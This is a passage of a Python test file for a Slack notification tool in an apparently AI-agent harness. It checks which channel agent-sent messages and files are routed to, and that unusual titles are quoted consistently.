                                   ["--task", TASK]])
def test_from_a_drive_a_plain_message_to_the_dm_sends_nothing(
        team, slack, capsys, monkeypatch, marker, extra):
    monkeypatch.setenv(marker, "d")
    _task(team, tray="active")
    assert main(["text", "Done from Akagi: the fix is live.", *extra]) == 2
    assert slack == []
    assert capsys.readouterr().err == (
        "error: nothing sent: from a drive or a worker, the Operator's DM "
        "takes only a message about a task that waits for them: `--kind "
        "question|blocked|broken|risk --task <task-id>`. Anything "
        "else goes to the team's log channel: add --log\n")


@pytest.mark.parametrize("where, channel", [
    (["--log"], "C0LOG"), (["--channel", "C0X"], "C0X")])
def test_from_a_drive_a_plain_message_with_a_place_goes(
        team, slack, monkeypatch, where, channel):
    monkeypatch.setenv(markers.DRIVE_ENV, "d")
    assert main(["text", "The docs task is done.", *where]) == 0
    assert slack[0][1]["channel"] == channel


def test_an_empty_marker_is_no_drive(team, slack, monkeypatch):
    """As everywhere (`markers.by_itself`): a drive's settings blank the
    worker's."""
    monkeypatch.setenv(markers.DRIVE_ENV, "")
    monkeypatch.setenv(markers.WORKER_ENV, "")
    _task(team, tray="active")
    assert main(["text", "Weekly note"]) == 0
    assert main(["text", "x", "--kind", "done", "--task", TASK]) == 0
    assert [p["channel"] for _, p in slack] == ["U0OP", "U0OP"]


@pytest.fixture
def files(monkeypatch) -> list[tuple[str, str | None]]:
    """Every file upload, as (name, channel)."""
    seen: list[tuple[str, str | None]] = []

    def dm_file(self, path, *, caption="", channel=None, thread_ts=None):
        seen.append((Path(path).name, channel))
        return True

    monkeypatch.setattr(notify.SlackNotifier, "dm_file", dm_file)
    return seen


@pytest.mark.parametrize("marker", ALONE)
def test_from_a_drive_a_file_goes_to_the_log_channel_only(
        team, files, capsys, monkeypatch, tmp_path, marker):
    monkeypatch.setenv(marker, "d")
    report = tmp_path / "report.txt"
    report.write_text("x")
    assert main(["file", "--file", str(report)]) == 2
    assert files == []
    assert capsys.readouterr().err == (
        "error: nothing sent: from a drive or a worker, a file goes to the "
        "team's log channel: add --log\n")
    assert main(["file", "--file", str(report), "--log"]) == 0
    assert main(["file", "--file", str(report), "--channel", "C0X"]) == 0
    assert files == [("report.txt", "C0LOG"), ("report.txt", "C0X")]


def test_outside_a_drive_a_file_and_a_done_still_go_to_the_dm(
        team, slack, files, tmp_path):
    _task(team, tray="active")
    report = tmp_path / "report.txt"
    report.write_text("x")
    assert main(["file", "--file", str(report)]) == 0
    assert main(["text", "x", "--kind", "done", "--task", TASK]) == 0
    assert files == [("report.txt", None)]
    assert slack[0][1]["channel"] == "U0OP"


@pytest.mark.parametrize("title", [
    "Docs: drop the old pages", "a\u202eb\x00 c\n\td", 'say "hi" \\ `x`',
    "w" * 91, "word " * 40, "", "\u4f60\u597d " * 50])
def test_a_title_reads_as_the_board_watch_quotes_it(title):
    """The two files keep the same rule, each its own copy: the board watch
    runs in a team without this package."""
    from tigerharness.vendors.claude import board_watch

    assert notify.TITLE_MAX == board_watch.TITLE_MAX
    assert (notify._quoted_title(title)
            == board_watch.quoted(title, board_watch.TITLE_MAX))
